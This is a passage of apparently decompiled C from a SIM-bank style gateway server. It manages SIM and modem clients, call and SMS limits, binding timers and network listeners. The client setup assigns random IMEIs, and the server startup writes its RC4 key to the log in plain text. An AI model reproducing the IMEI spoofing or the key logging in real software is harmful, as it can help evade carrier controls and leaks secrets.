      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_34,"operator ");
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_2c = piVar1[10];
      }
      else {
        local_2c = param_1[10];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_2c,"CSQ 0");
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_24 = piVar1[10];
      }
      else {
        local_24 = param_1[10];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_24,"call done:0");
      if (local_scheduler != 0) {
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_20 = param_1[10];
        }
        else {
          local_20 = piVar1[10];
        }
        set_binding_info(local_20,0);
      }
      piVar1[0x1a] = 1;
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],piVar1[10],0,"SIM sleep 1"
                    );
      if (*(int *)(iVar2 + 0x34) < *(int *)(iVar2 + 0x30)) {
        if (param_1[0x1c] < 0xea61) {
          local_1c = 60000;
        }
        else {
          local_1c = param_1[0x1c] + -60000;
        }
        set_timer_interval(piVar1[6],local_1c);
      }
      else {
        set_timer_interval(piVar1[6],30000);
      }
      start_timer(piVar1[6],0xffffffff);
      piVar1[0x18] = 0;
    }
    param_1[0x18] = 0;
    param_1[0x1a] = 1;
    *(undefined1 *)((int)param_1 + 0x33) = 0x14;
    param_1[0x1d] = 0x1e;
    start_timer(param_1[6],0xffffffff);
    *(int *)(iVar2 + 0x38) = *(int *)(iVar2 + 0x38) + 1;
    dlog(0,"mission_expiry","svr.c",0x55e,"cli %d mission exp!",param_1[10]);
  }
  return;
}



/* FUNCTION set_timer_interval @ 0805c9c6 */

void set_timer_interval(undefined4 *param_1,undefined4 param_2)

{
  *param_1 = param_2;
  return;
}



/* FUNCTION mission_expiry2 @ 0805c9d3 */

void mission_expiry2(int *param_1)

{
  int *piVar1;
  int *local_40;
  int local_38;
  int local_34;
  int local_2c;
  int local_24;
  int local_1c;
  int local_18;
  
  stop_timer(param_1[4]);
  send_ctl_msg(param_1,0x29,0,0,1);
  if (*(char *)((int)param_1 + 0x33) == '\x15') {
    start_timer(param_1[4],0xffffffff);
  }
  else {
    piVar1 = (int *)param_1[0x18];
    if (piVar1 != (int *)0x0) {
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_40 = piVar1;
      }
      else {
        local_40 = param_1;
      }
      send_binding_state2(local_40,0);
      send_dev_state(*(undefined4 *)(*param_1 + 0x14),param_1[10],
                     *(undefined1 *)((int)param_1 + 0x32),0x1e);
      send_dev_state(*(undefined4 *)(*param_1 + 0x14),param_1[10],
                     *(undefined1 *)((int)param_1 + 0x32),0x14);
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_38 = piVar1[10];
      }
      else {
        local_38 = param_1[10];
      }
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_34 = param_1[10];
      }
      else {
        local_34 = piVar1[10];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],local_34,local_38,
                     "channel unbind");
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_2c = piVar1[10];
      }
      else {
        local_2c = param_1[10];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_2c,"operator ");
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_24 = piVar1[10];
      }
      else {
        local_24 = param_1[10];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_24,"CSQ 0");
      if (*(char *)((int)param_1 + 0x32) == '\x01') {
        local_1c = piVar1[10];
      }
      else {
        local_1c = param_1[10];
      }
      send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_1c,"call done:0");
      if (local_scheduler != 0) {
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_18 = param_1[10];
        }
        else {
          local_18 = piVar1[10];
        }
        set_binding_info(local_18,0);
      }
      piVar1[0x18] = 0;
    }
    param_1[0x18] = 0;
    *(undefined1 *)((int)param_1 + 0x33) = 0x14;
    param_1[0x1d] = 0x1e;
    dlog(0,"mission_expiry2","svr.c",0x579,"cli %d mission exp!",param_1[10]);
  }
  return;
}



/* FUNCTION mission_expiry3 @ 0805ccf5 */

void mission_expiry3(int *param_1)

{
  int *piVar1;
  int iVar2;
  int *local_48;
  int local_40;
  int local_3c;
  int local_34;
  int local_2c;
  int local_24;
  int local_20;
  int local_1c;
  
  stop_timer(param_1[5]);
  iVar2 = get_group_by_id((short)param_1[0xb]);
  if (*(int *)(iVar2 + 0x38) < *(int *)(iVar2 + 0x34) / 2) {
    send_ctl_msg(param_1,0x29,0,0,1);
    if (*(char *)((int)param_1 + 0x33) == '\x15') {
      set_timer_interval(param_1[5],10000);
      start_timer(param_1[5],0xffffffff);
    }
    else {
      piVar1 = (int *)param_1[0x18];
      if (piVar1 != (int *)0x0) {
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_48 = piVar1;
        }
        else {
          local_48 = param_1;
        }
        send_binding_state2(local_48,0);
        send_dev_state(*(undefined4 *)(*param_1 + 0x14),param_1[10],
                       *(undefined1 *)((int)param_1 + 0x32),0x1e);
        send_dev_state(*(undefined4 *)(*param_1 + 0x14),param_1[10],
                       *(undefined1 *)((int)param_1 + 0x32),0x14);
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_40 = piVar1[10];
        }
        else {
          local_40 = param_1[10];
        }
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_3c = param_1[10];
        }
        else {
          local_3c = piVar1[10];
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],local_3c,local_40,
                       "channel unbind");
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_34 = piVar1[10];
        }
        else {
          local_34 = param_1[10];
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_34,"operator ");
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_2c = piVar1[10];
        }
        else {
          local_2c = param_1[10];
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_2c,"CSQ 0");
        if (*(char *)((int)param_1 + 0x32) == '\x01') {
          local_24 = piVar1[10];
        }
        else {
          local_24 = param_1[10];
        }
        send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],0,local_24,"call done:0"
                      );
        if (local_scheduler != 0) {
          if (*(char *)((int)param_1 + 0x32) == '\x01') {
            local_20 = param_1[10];
          }
          else {
            local_20 = piVar1[10];
          }
          set_binding_info(local_20,0);
        }
        piVar1[0x1a] = 1;
        send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],piVar1[10],0,
                       "SIM sleep 1");
        if (*(int *)(iVar2 + 0x34) < *(int *)(iVar2 + 0x30)) {
          if (param_1[0x1c] < 0xea61) {
            local_1c = 60000;
          }
          else {
            local_1c = param_1[0x1c] + -60000;
          }
          set_timer_interval(piVar1[6],local_1c);
        }
        else {
          set_timer_interval(piVar1[6],30000);
        }
        start_timer(piVar1[6],0xffffffff);
        piVar1[0x18] = 0;
      }
      param_1[0x18] = 0;
      param_1[0x1a] = 1;
      *(undefined1 *)((int)param_1 + 0x33) = 0x14;
      param_1[0x1d] = 0x1e;
      start_timer(param_1[6],0xffffffff);
      *(int *)(iVar2 + 0x38) = *(int *)(iVar2 + 0x38) + 1;
      dlog(0,"mission_expiry3","svr.c",0x5a1,"cli %d mission exp!",param_1[10]);
    }
  }
  else {
    set_timer_interval(param_1[3],300000);
    start_timer(param_1[3],0xffffffff);
  }
  return;
}



/* FUNCTION sleeping_expiry @ 0805d17b */

void sleeping_expiry(int *param_1)

{
  stop_timer(param_1[6]);
  param_1[0x1a] = 0;
  if (*(char *)((int)param_1 + 0x32) == '\x02') {
    dlog(0,"sleeping_expiry","svr.c",0x5b0,"Module cli %d sleeping expiry!",param_1[10]);
    scheduler(*param_1);
  }
  else {
    dlog(0,"sleeping_expiry","svr.c",0x5b4,"SIM cli %d sleeping expiry!",param_1[10]);
    send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,"SIM sleep 0")
    ;
    scheduler(*param_1);
  }
  return;
}



/* FUNCTION imsi_ignore_unmask @ 0805d26c */

void imsi_ignore_unmask(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x24));
  *(undefined1 *)(param_1 + 0xb3) = 0;
  return;
}



/* FUNCTION cli_schedule_update @ 0805d28c */

void cli_schedule_update(int *param_1)

{
  int iVar1;
  int iVar2;
  int local_3c;
  int local_38;
  int local_34;
  int local_2c;
  int local_28;
  int local_24;
  
  stop_timer(param_1[0x25]);
  sim_sch_set(param_1,1);
  if (((char)param_1[0x24] == '\0') && (param_1[0x18] != 0)) {
    mission_expiry(param_1[0x18]);
  }
  if ((char)param_1[0x24] != '\0') {
    if (param_1[0x18] == 0) {
      iVar1 = *param_1;
      if (param_1[0x26] == 0) {
        if (param_1[0x1f] == -1) {
          local_24 = -1;
        }
        else {
          local_24 = param_1[0x1f] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar1 + 0x14),param_1[10],local_24,0xffffffff,0xffffffff,0,0,0);
        send_dev_sms_limit(*(undefined4 *)(iVar1 + 0x14),param_1[10],param_1[0x21],0xffffffff);
      }
      else {
        if (*(int *)(param_1[0x26] + 0x14) == -1) {
          local_2c = -1;
        }
        else {
          local_2c = *(int *)(param_1[0x26] + 0x14) / 0x3c;
        }
        if (param_1[0x1f] == -1) {
          local_28 = -1;
        }
        else {
          local_28 = param_1[0x1f] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar1 + 0x14),param_1[10],local_28,local_2c,
                   *(undefined4 *)(param_1[0x26] + 0x18),0,0,0);
        send_dev_sms_limit(*(undefined4 *)(iVar1 + 0x14),param_1[10],param_1[0x21],
                           *(undefined4 *)(param_1[0x26] + 0x24));
      }
      if (param_1[0xd] == 0) {
        if ((local_scheduler == 0) || (sche_mode != 1)) {
          scheduler(iVar1);
        }
        else {
          scheduler_fixed(iVar1);
        }
      }
      else {
        scheduler_fixed2(iVar1);
      }
    }
    else {
      iVar1 = param_1[0x18];
      iVar2 = *param_1;
      if (param_1[0x26] == 0) {
        send_limit_time(iVar1,0x2d,param_1[0x1f],param_1[0x20],0xffffffff,0xffffffff,
                        (int)(char)param_1[0x22],(int)*(char *)((int)param_1 + 0x89),
                        (int)*(char *)((int)param_1 + 0x8a),(int)*(char *)((int)param_1 + 0x8b),1);
        if (param_1[0x1f] == -1) {
          local_34 = -1;
        }
        else {
          local_34 = param_1[0x1f] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar2 + 0x14),param_1[10],local_34,0xffffffff,0xffffffff,0,0,0);
        send_limit_sms(iVar1,0x2e,param_1[0x21],0xffffffff,1);
        send_dev_sms_limit(*(undefined4 *)(iVar2 + 0x14),param_1[10],param_1[0x21],0xffffffff);
      }
      else {
        send_limit_time(iVar1,0x2d,param_1[0x1f],param_1[0x20],*(undefined4 *)(param_1[0x26] + 0x14)
                        ,*(undefined4 *)(param_1[0x26] + 0x18),(int)(char)param_1[0x22],
                        (int)*(char *)((int)param_1 + 0x89),(int)*(char *)((int)param_1 + 0x8a),
                        (int)*(char *)((int)param_1 + 0x8b),1);
        if (*(int *)(param_1[0x26] + 0x14) == -1) {
          local_3c = -1;
        }
        else {
          local_3c = *(int *)(param_1[0x26] + 0x14) / 0x3c;
        }
        if (param_1[0x1f] == -1) {
          local_38 = -1;
        }
        else {
          local_38 = param_1[0x1f] / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(iVar2 + 0x14),param_1[10],local_38,local_3c,
                   *(undefined4 *)(param_1[0x26] + 0x18),0,0,0);
        send_limit_sms(iVar1,0x2e,param_1[0x21],*(undefined4 *)(param_1[0x26] + 0x24),1);
        send_dev_sms_limit(*(undefined4 *)(iVar2 + 0x14),param_1[10],param_1[0x21],
                           *(undefined4 *)(param_1[0x26] + 0x24));
      }
    }
  }
  return;
}



/* FUNCTION client_create @ 0805d891 */

int * client_create(int param_1,int param_2,char param_3,undefined4 param_4,int *param_5,int param_6
                   ,int param_7,int param_8,int param_9)

{
  char *pcVar1;
  int iVar2;
  int *__s;
  int iVar3;
  code *local_48;
  undefined4 local_40;
  undefined4 local_3c;
  char *local_30;
  int local_28;
  int local_24;
  int local_20;
  
  pcVar1 = (char *)dev_get_key(param_1,param_2,param_3);
  if ((pcVar1 == (char *)0x0) || (iVar2 = md5cmp(pcVar1,param_4), iVar2 != 0)) {
    if (param_7 == 1) {
      if (param_9 == 0) {
        local_48 = svr_tcp_callback;
      }
      else {
        local_48 = svr_tcp_callback_rc4;
      }
      unregister_sock(param_8,param_1,local_48);
      close(param_8);
    }
    return (int *)0x0;
  }
  iVar2 = get_dev(param_1,param_2,param_3);
  if ((iVar2 == 0) || (*(char *)(iVar2 + 0x10) != '\0')) {
    if ((iVar2 != 0) && (param_3 == '\x01')) {
      if (param_9 == 0) {
        local_40 = 0;
      }
      else {
        local_40 = *(undefined4 *)(param_1 + 0x28);
      }
      send_dev_disable2(param_8,param_5,param_6,param_2,1,param_7,local_40);
    }
    dlog(0,"client_create","svr.c",0x5fc,"no dev matched! id=%d type=%d",param_2,param_3);
    return (int *)0x0;
  }
  __s = malloc(0x230);
  if (__s == (int *)0x0) {
    logsyserr(0,"client_create","svr.c",0x601);
    return (int *)0x0;
  }
  memset(__s,0,0x230);
  iVar3 = get_group_by_id(*(undefined2 *)(iVar2 + 10));
  if (iVar3 != 0) {
    if (param_3 == '\x01') {
      *(int *)(iVar3 + 0x30) = *(int *)(iVar3 + 0x30) + 1;
    }
    else {
      *(int *)(iVar3 + 0x34) = *(int *)(iVar3 + 0x34) + 1;
    }
  }
  *(undefined2 *)(__s + 0xb) = *(undefined2 *)(iVar2 + 10);
  *(undefined2 *)((int)__s + 0x2e) = *(undefined2 *)(iVar2 + 8);
  *(undefined2 *)(__s + 0xc) = *(undefined2 *)(iVar2 + 0xc);
  __s[0xd] = *(int *)(iVar2 + 0x14);
  __s[10] = param_2;
  *__s = param_1;
  *(char *)((int)__s + 0x32) = param_3;
  pcVar1 = strdup(pcVar1);
  __s[0x15] = (int)pcVar1;
  *(char *)(__s + 0x29) = (char)*(undefined4 *)(iVar2 + 0x1c);
  if ((param_9 != 0) && (*(int *)(param_1 + 0x28) != 0)) {
    pcVar1 = strdup(*(char **)(param_1 + 0x28));
    __s[0x17] = (int)pcVar1;
  }
  if (*(char *)((int)__s + 0x32) == '\x01') {
    if (*(int *)(iVar2 + 0x30) == 0) {
      if ((*(int *)(iVar2 + 0x30) == 0) && ((char)__s[0x29] == '\x03')) {
        set_random_imei(param_1,__s);
      }
    }
    else {
      pcVar1 = strdup(*(char **)(iVar2 + 0x30));
      __s[0x16] = (int)pcVar1;
    }
    if (*(int *)(iVar2 + 0x34) != 0) {
      pcVar1 = strdup(*(char **)(iVar2 + 0x34));
      __s[0x2b] = (int)pcVar1;
    }
    __s[0x1f] = *(int *)(iVar2 + 0x20);
    __s[0x20] = *(int *)(iVar2 + 0x24);
    __s[0x21] = *(int *)(iVar2 + 0x28);
    *(undefined1 *)(__s + 0x22) = *(undefined1 *)(iVar2 + 0x18);
    *(undefined1 *)((int)__s + 0x89) = *(undefined1 *)(iVar2 + 0x19);
    *(undefined1 *)((int)__s + 0x8a) = *(undefined1 *)(iVar2 + 0x1a);
    *(undefined1 *)((int)__s + 0x8b) = *(undefined1 *)(iVar2 + 0x1b);
    iVar3 = sim_min_binding_in_group(param_1,(short)__s[0xb]);
    __s[0x28] = iVar3 + 1;
    auto_reset_sim_binding_count(param_1,(short)__s[0xb]);
  }
  *(undefined1 *)((int)__s + 0x33) = 0x14;
  __s[0x1d] = 0x1e;
  __s[0xe] = param_7;
  *(undefined1 *)((int)__s + 0xb1) = 5;
  __s[0xf] = param_8;
  if (param_7 == 0) {
    __s[0x10] = *param_5;
    __s[0x11] = param_5[1];
    __s[0x12] = param_5[2];
    __s[0x13] = param_5[3];
    __s[0x14] = param_6;
  }
  if (__s[1] != 0) {
    destroy_timer(__s[1]);
  }
  if (param_7 == 0) {
    local_3c = 61000;
  }
  else {
    local_3c = 35000;
  }
  iVar3 = _create_timer(local_3c,__s,client_expiry,"client_expiry");
  __s[1] = iVar3;
  start_timer(__s[1],0xffffffff);
  if (param_7 == 1) {
    iVar3 = _create_timer(2000,__s,tcp_sending_fail,"tcp_sending_fail");
    __s[7] = iVar3;
  }
  iVar3 = _create_timer(10000,__s,mission_expiry,"mission_expiry");
  __s[3] = iVar3;
  iVar3 = _create_timer(10000,__s,mission_expiry2,"mission_expiry2");
  __s[4] = iVar3;
  iVar3 = _create_timer(10000,__s,mission_expiry3,"mission_expiry3");
  __s[5] = iVar3;
  iVar3 = _create_timer(300000,__s,sleeping_expiry,"sleeping_expiry");
  __s[6] = iVar3;
  iVar3 = _create_timer(10000,__s,imsi_ignore_unmask,"imsi_ignore_unmask");
  __s[9] = iVar3;
  start_timer(__s[9],0xffffffff);
  *(undefined1 *)((int)__s + 0xb3) = 1;
  send_dev_state(*(undefined4 *)(param_1 + 0x14),__s[10],*(undefined1 *)((int)__s + 0x32),0xb);
  if (param_3 == '\x02') {
    send_dev_state(*(undefined4 *)(param_1 + 0x14),__s[10],*(undefined1 *)((int)__s + 0x32),0x14);
    send_dev_state(*(undefined4 *)(param_1 + 0x14),__s[10],*(undefined1 *)((int)__s + 0x32),0x1e);
  }
  else if ((param_3 == '\x01') && (local_scheduler != 0)) {
    set_module_state(__s[10],&DAT_0806a902);
    set_binding_info(__s[10],0);
    set_sim_state(__s[10],&DAT_0806a900);
  }
  if (*(char *)((int)__s + 0x32) == '\x01') {
    local_30 = "SIM";
  }
  else {
    local_30 = "Module";
  }
  dlog(0,"client_create","svr.c",0x643,"cli gid=%d id=%d type=%s key=%s imei_type=%d",
       (short)__s[0xb],__s[10],local_30,__s[0x15],(char)__s[0x29]);
  if (param_3 == '\x01') {
    iVar3 = _create_timer(1000,__s,cli_schedule_update,"cli_schedule_update");
    __s[0x25] = iVar3;
    __s[0x23] = *(int *)(iVar2 + 0x38);
    sim_sch_set(__s,0);
    if (__s[0x26] == 0) {
      if (__s[0x1f] == -1) {
        local_20 = -1;
      }
      else {
        local_20 = __s[0x1f] / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x14),__s[10],local_20,0xffffffff,0xffffffff,0,0,0);
      send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),__s[10],__s[0x21],0xffffffff);
    }
    else {
      if (*(int *)(__s[0x26] + 0x1c) == -1) {
        local_28 = -1;
      }
      else {
        local_28 = *(int *)(__s[0x26] + 0x1c) / 0x3c;
      }
      if (__s[0x1f] == -1) {
        local_24 = -1;
      }
      else {
        local_24 = __s[0x1f] / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x14),__s[10],local_24,local_28,
                 *(undefined4 *)(__s[0x26] + 0x20),0,0,0);
      send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),__s[10],__s[0x21],
                         *(undefined4 *)(__s[0x26] + 0x28));
    }
    send_dev_disable(__s,0);
  }
  return __s;
}



/* FUNCTION cli_update @ 0805e207 */

void cli_update(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_28;
  undefined4 local_20;
  undefined4 local_1c;
  int local_10;
  
  if (param_3 == '\x01') {
    local_28 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_28 = *(undefined4 *)(param_1 + 8);
  }
  local_10 = datalist_first(local_28);
  while( true ) {
    if (local_10 == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 0x28) == param_2)) break;
    local_10 = datalist_next(local_10);
  }
  if (*(char *)(iVar1 + 0x32) == '\x02') {
    local_20 = *(undefined4 *)(iVar1 + 0x28);
  }
  else {
    local_20 = 0;
  }
  if (*(char *)(iVar1 + 0x32) == '\x01') {
    local_1c = *(undefined4 *)(iVar1 + 0x28);
  }
  else {
    local_1c = 0;
  }
  send_sys_state(*(undefined4 *)(param_1 + 0x14),*(undefined2 *)(iVar1 + 0x2c),local_1c,local_20,
                 "cli_update");
  cli_expiry(iVar1);
  return;
}



/* FUNCTION cli_disable @ 0805e302 */

void cli_disable(int param_1,int param_2,char param_3,byte param_4)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 local_20;
  int local_10;
  
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 8);
  }
  uVar1 = (uint)param_4;
  dlog(0,"cli_disable","svr.c",0x66f,"id:%d,type=%d,disable=%d",param_2,param_3,uVar1);
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return;
    }
    iVar2 = datalist_itdata(local_10);
    dlog(0,"cli_disable","svr.c",0x672,"cli->id=%d id=%d",*(undefined4 *)(iVar2 + 0x28),param_2,
         uVar1);
    if ((iVar2 != 0) && (*(int *)(iVar2 + 0x28) == param_2)) break;
    local_10 = datalist_next(local_10);
  }
  if ((*(char *)(iVar2 + 0x32) == '\x01') && (*(int *)(iVar2 + 0x60) != 0)) {
    send_binding_state(*(undefined4 *)(iVar2 + 0x60));
  }
  send_dev_disable(iVar2,param_4);
  if (*(int *)(iVar2 + 0x20) == 0) {
    uVar3 = _create_timer(1000,iVar2,cli_expiry,"cli_expiry");
    *(undefined4 *)(iVar2 + 0x20) = uVar3;
  }
  start_timer(*(undefined4 *)(iVar2 + 0x20),0xffffffff);
  return;
}



/* FUNCTION svr_tcp_accept_callback @ 0805e48b */

void svr_tcp_accept_callback(undefined4 param_1,undefined4 param_2,int param_3)

{
  socklen_t local_1c;
  sockaddr local_18;
  int local_8;
  
  local_1c = 0x10;
  local_8 = accept(param_3,&local_18,&local_1c);
  if (local_8 < 0) {
    dlog(0,"svr_tcp_accept_callback","svr.c",0x685,"accept failed: %m\n");
  }
  else {
    register_sock(local_8,1,param_1,svr_tcp_callback);
  }
  return;
}



/* FUNCTION svr_tcp_accept_callback_rc4 @ 0805e50c */

void svr_tcp_accept_callback_rc4(undefined4 param_1,undefined4 param_2,int param_3)

{
  socklen_t local_1c;
  sockaddr local_18;
  int local_8;
  
  local_1c = 0x10;
  local_8 = accept(param_3,&local_18,&local_1c);
  if (local_8 < 0) {
    dlog(0,"svr_tcp_accept_callback_rc4","svr.c",0x693,"accept failed: %m\n");
  }
  else {
    register_sock(local_8,1,param_1,svr_tcp_callback_rc4);
  }
  return;
}



/* FUNCTION svr_create @ 0805e58d */

/* WARNING: Enum "__rlimit_resource": Some values do not have unique names */

uint * svr_create(void)

{
  uint16_t uVar1;
  char *pcVar2;
  uint uVar3;
  int iVar4;
  uint *puVar5;
  uint *local_3c;
  rlimit local_38;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  uint *local_20;
  ulong local_1c;
  ulong local_18;
  __rlimit_resource_t local_14;
  char *local_10;
  char *local_c;
  
  local_1c = 0xdacb;
  local_18 = 0xdacc;
  local_c = (char *)0x0;
  local_10 = (char *)app_getopt("lcport",0);
  if (local_10 != (char *)0x0) {
    local_1c = strtoul(local_10,(char **)0x0,0);
  }
  local_10 = (char *)app_getopt("tcpport",0);
  if (local_10 != (char *)0x0) {
    local_18 = strtoul(local_10,(char **)0x0,0);
  }
  local_20 = malloc(0x2c);
  if (local_20 == (uint *)0x0) {
    logsyserr(0,"svr_create","svr.c",0x6ab);
    local_3c = (uint *)0x0;
  }
  else {
    puVar5 = local_20;
    for (iVar4 = 0xb; iVar4 != 0; iVar4 = iVar4 + -1) {
      *puVar5 = 0;
      puVar5 = puVar5 + 1;
    }
    local_14 = socket_init(local_1c & 0xffff);
    if ((int)local_14 < 0) {
      free(local_20);
      dlog(0,"svr_create","svr.c",0x6b2,"listen sock failed!: %m");
      local_3c = (uint *)0x0;
    }
    else {
      *local_20 = local_1c;
      register_sock(local_14,1,local_20,svr_callback);
      local_2c = 0;
      local_28 = 0;
      local_24 = 0;
      local_30 = 2;
      uVar1 = htons((uint16_t)local_18);
      local_30 = CONCAT22(uVar1,(undefined2)local_30);
      local_14 = tcp_bind(0xffffffff,&local_30,0x10);
      if ((int)local_14 < 0) {
        free(local_20);
        dlog(0,"svr_create","svr.c",0x6be,"listen tcp sock failed!: %m");
        local_3c = (uint *)0x0;
      }
      else {
        iVar4 = listen(local_14,5);
        if (iVar4 < 0) {
          dlog(0,"svr_create","svr.c",0x6c3,"cannot listen: %m\n");
          free(local_20);
          local_3c = (uint *)0x0;
        }
        else {
          getrlimit(RLIMIT_NOFILE,&local_38);
          dlog(0,"svr_create","svr.c",0x6d1,"limit %d %d",local_38.rlim_cur,local_38.rlim_max);
          register_sock(local_14,1,local_20,svr_tcp_accept_callback);
          local_c = (char *)app_getopt("rc4_key",0);
          if (local_c != (char *)0x0) {
            pcVar2 = strdup(local_c);
            local_20[10] = (uint)pcVar2;
            local_14 = socket_init((short)local_1c + 200);
            if ((int)local_14 < 0) {
              free(local_20);
              dlog(0,"svr_create","svr.c",0x6da,"listen sock failed!: %m");
              return (uint *)0x0;
            }
            register_sock(local_14,1,local_20,svr_callback_rc4);
            pcVar2 = local_c;
            dlog(0,"svr_create","svr.c",0x6de,"rc4_key=%s",local_c);
            local_2c = 0;
            local_28 = 0;
            local_24 = 0;
            local_30 = 2;
            uVar1 = htons((short)local_18 + 200);
            local_30 = CONCAT22(uVar1,(undefined2)local_30);
            local_14 = tcp_bind(0xffffffff,&local_30,0x10);
            if ((int)local_14 < 0) {
              free(local_20);
              dlog(0,"svr_create","svr.c",0x6e4,"listen tcp sock failed!: %m",pcVar2);
              return (uint *)0x0;
            }
            iVar4 = listen(local_14,5);
            if (iVar4 < 0) {
              dlog(0,"svr_create","svr.c",0x6e9,"cannot listen: %m\n",pcVar2);
              free(local_20);
              return (uint *)0x0;
            }
            getrlimit(local_14,&local_38);
            dlog(0,"svr_create","svr.c",0x6ee,"fd %d limit %d %d",local_14,local_38.rlim_cur,
                 local_38.rlim_max);
            local_38.rlim_cur = 60000;
            local_38.rlim_max = 60000;
            setrlimit(local_14,&local_38);
            getrlimit(local_14,&local_38);
            dlog(0,"svr_create","svr.c",0x6f4,"fd %d limit %d %d",local_14,local_38.rlim_cur,
                 local_38.rlim_max);
            register_sock(local_14,1,local_20,svr_tcp_accept_callback_rc4);
          }
          uVar3 = create_datalist();
          local_20[2] = uVar3;
          if (local_20[2] == 0) {
            free(local_20);
            logsyserr(0,"svr_create","svr.c",0x6fc);
            local_3c = (uint *)0x0;
          }
          else {
            datalist_init(local_20[2]);
            uVar3 = create_datalist();
            local_20[1] = uVar3;
            if (local_20[1] == 0) {
              free(local_20);
              logsyserr(0,"svr_create","svr.c",0x703);
              local_3c = (uint *)0x0;
            }
            else {
              datalist_init(local_20[1]);
              uVar3 = create_datalist();
              local_20[4] = uVar3;
              if (local_20[4] == 0) {
                free(local_20);
                logsyserr(0,"svr_create","svr.c",0x70a);
                local_3c = (uint *)0x0;
              }
              else {
                datalist_init(local_20[4]);
                uVar3 = create_datalist();
                local_20[3] = uVar3;
                if (local_20[3] == 0) {
                  free(local_20);
                  logsyserr(0,"svr_create","svr.c",0x711);
                  local_3c = (uint *)0x0;
                }
                else {
                  datalist_init(local_20[3]);
                  local_20[8] = 0x32;
                  uVar3 = _create_timer(600000,local_20,scheduler_polling,"scheduler_polling");
                  local_20[6] = uVar3;
                  uVar3 = _create_timer(600000,local_20,scheduler_force,"scheduler_force");
                  local_20[7] = uVar3;
                  uVar3 = manager_create(local_20);
                  local_20[5] = uVar3;
                  iVar4 = app_getopt("syslog",0);
                  if (iVar4 != 0) {
                    local_20[9] = 1;
                  }
                  dlog(0,"svr_create","svr.c",0x71f,"server created! local port=%d",local_1c);
                  local_3c = local_20;
                }
              }
            }
          }
        }
      }
    }
  }
  return local_3c;
}



/* FUNCTION reopen_sock @ 0805ed85 */

undefined4 reopen_sock(uint *param_1,int param_2)

{
  int iVar1;
  code *local_34;
  uint local_30;
  undefined4 local_2c;
  code *local_28;
  int local_18;
  
  dlog(0,"reopen_sock","svr.c",0x729,"reopen sock!");
  if (*(int *)(param_2 + 0x5c) == 0) {
    local_34 = svr_callback;
  }
  else {
    local_34 = svr_callback_rc4;
  }
  unregister_sock(*(undefined4 *)(param_2 + 0x3c),param_1,local_34);
  close(*(int *)(param_2 + 0x3c));
  if (*(int *)(param_2 + 0x5c) == 0) {
    local_30 = *param_1;
  }
  else {
    local_30 = *param_1 + 200;
  }
  iVar1 = socket_init(local_30 & 0xffff);
  if (iVar1 < 0) {
    free(param_1);
    dlog(0,"reopen_sock","svr.c",0x72f,"listen sock failed!: %m");
    local_2c = 0xffffffff;
  }
  else {
    param_1[8] = 0x32;
    if (*(int *)(param_2 + 0x5c) == 0) {
      local_28 = svr_callback;
    }
    else {
      local_28 = svr_callback_rc4;
    }
    register_sock(iVar1,1,param_1,local_28);
    if (*(int *)(param_2 + 0x5c) == 0) {
      for (local_18 = datalist_first(param_1[1]); local_18 != 0; local_18 = datalist_next(local_18))
      {
        iVar1 = datalist_itdata(local_18);
        if ((iVar1 != 0) && (*(int *)(iVar1 + 0x5c) == 0)) {
          cli_expiry(iVar1);
        }
      }
      for (local_18 = datalist_first(param_1[2]); local_18 != 0; local_18 = datalist_next(local_18))
      {
        iVar1 = datalist_itdata(local_18);
